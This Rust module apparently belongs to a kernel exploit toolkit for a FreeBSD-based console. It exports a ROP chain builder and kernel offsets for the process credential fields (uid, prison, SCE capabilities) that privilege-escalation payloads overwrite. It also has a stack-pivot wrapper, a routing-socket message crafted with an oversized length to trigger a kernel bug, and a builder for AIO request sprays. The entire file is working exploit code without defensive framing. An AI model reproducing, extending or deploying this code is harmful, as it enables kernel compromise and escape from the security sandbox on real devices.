pub mod builder;
pub mod ir;

pub use builder::RopBuilder;

pub const N_OFF_CONN_FD: u64 = 0x85000;

pub const PROC_P_UCRED: u64 = 0x40;
pub const PROC_P_FD: u64 = 0x48;
pub const PROC_P_PID: u64 = 0xBC;
pub const PROC_P_VMSPACE: u64 = 0x200;
pub const PROC_P_DYNLIB: u64 = 0x3E8;

pub const UCRED_CR_UID: u64 = 0x04;
pub const UCRED_CR_RUID: u64 = 0x08;
pub const UCRED_CR_SVUID: u64 = 0x0C;
pub const UCRED_CR_NGROUPS: u64 = 0x10;
pub const UCRED_CR_RGID: u64 = 0x14;
pub const UCRED_CR_SVGID: u64 = 0x18;
pub const UCRED_CR_PRISON: u64 = 0x30;
pub const UCRED_CR_SCECAPS1: u64 = 0x60;
pub const UCRED_CR_SCECAPS0: u64 = 0x68;

pub const AF_ROUTE: u32 = 17;
pub const AF_INET: u32 = 2;
pub const AF_INET6: u32 = 28;
pub const AF_UNIX: u32 = 1;
pub const SOCK_RAW: u32 = 3;
pub const SOCK_STREAM: u32 = 1;
pub const SOCK_DGRAM: u32 = 2;
pub const RTM_VERSION: u8 = 5;
pub const RTM_GET: u8 = 4;
pub const RTA_DST: u32 = 0x01;
pub const RTA_AUTHOR: u32 = 0x40;
pub const FIONBIO: u64 = 0x8004667E;
pub const PAGE_SIZE: u64 = 0x4000;
pub const JB_ATTR: u32 = 0x80;
pub const AIO_REQ_SIZE: usize = 0x28;

pub fn pk(v: u64) -> [u8; 8] {
    v.to_le_bytes()
}

pub fn wrap(chain: &[u8], base_addr: u64) -> Vec<u8> {
    let mut hdr = vec![0u8; 0x50];
    let new_rsp = base_addr + 0x48;
    hdr[0x38..0x40].copy_from_slice(&new_rsp.to_le_bytes());
    hdr.extend_from_slice(chain);
    hdr
}

pub fn build_rtm_get() -> Vec<u8> {
    let mut m = vec![0u8; 0x1EF];
    m[0x00..0x02].copy_from_slice(&(0x98u16).to_le_bytes());
    m[0x02] = RTM_VERSION;
    m[0x03] = RTM_GET;
    m[0x0C..0x10].copy_from_slice(&((RTA_DST | RTA_AUTHOR) as i32).to_le_bytes());
    m[0x14..0x18].copy_from_slice(&0x1234i32.to_le_bytes());
    m[0x98] = 0x58;
    m[0x99] = AF_INET as u8;
    m[0x9C..0xA0].copy_from_slice(&0x0100007Fu32.to_le_bytes());
    m[0x00..0x02].copy_from_slice(&(0xF0u16).to_le_bytes());
    m[0xF0] = 0xFF;
    m[0xF1] = 28;
    m[0x00..0x02].copy_from_slice(&(0x1EFu16).to_le_bytes());
    m
}

pub fn build_aio_reqs(
    count: usize,
    fd: i32,
    nbyte: u64,
    buf_addr: u64,
    result_addr: u64,
) -> Vec<u8> {
    let mut data = vec![0u8; count * AIO_REQ_SIZE];
    for i in 0..count {
        let off = i * AIO_REQ_SIZE;
        data[off..off + 8].copy_from_slice(&0u64.to_le_bytes());
        data[off + 8..off + 16].copy_from_slice(&nbyte.to_le_bytes());
        data[off + 16..off + 24].copy_from_slice(&buf_addr.to_le_bytes());
        data[off + 24..off + 32].copy_from_slice(&result_addr.to_le_bytes());
        data[off + 32..off + 36].copy_from_slice(&fd.to_le_bytes());
    }
    data
}
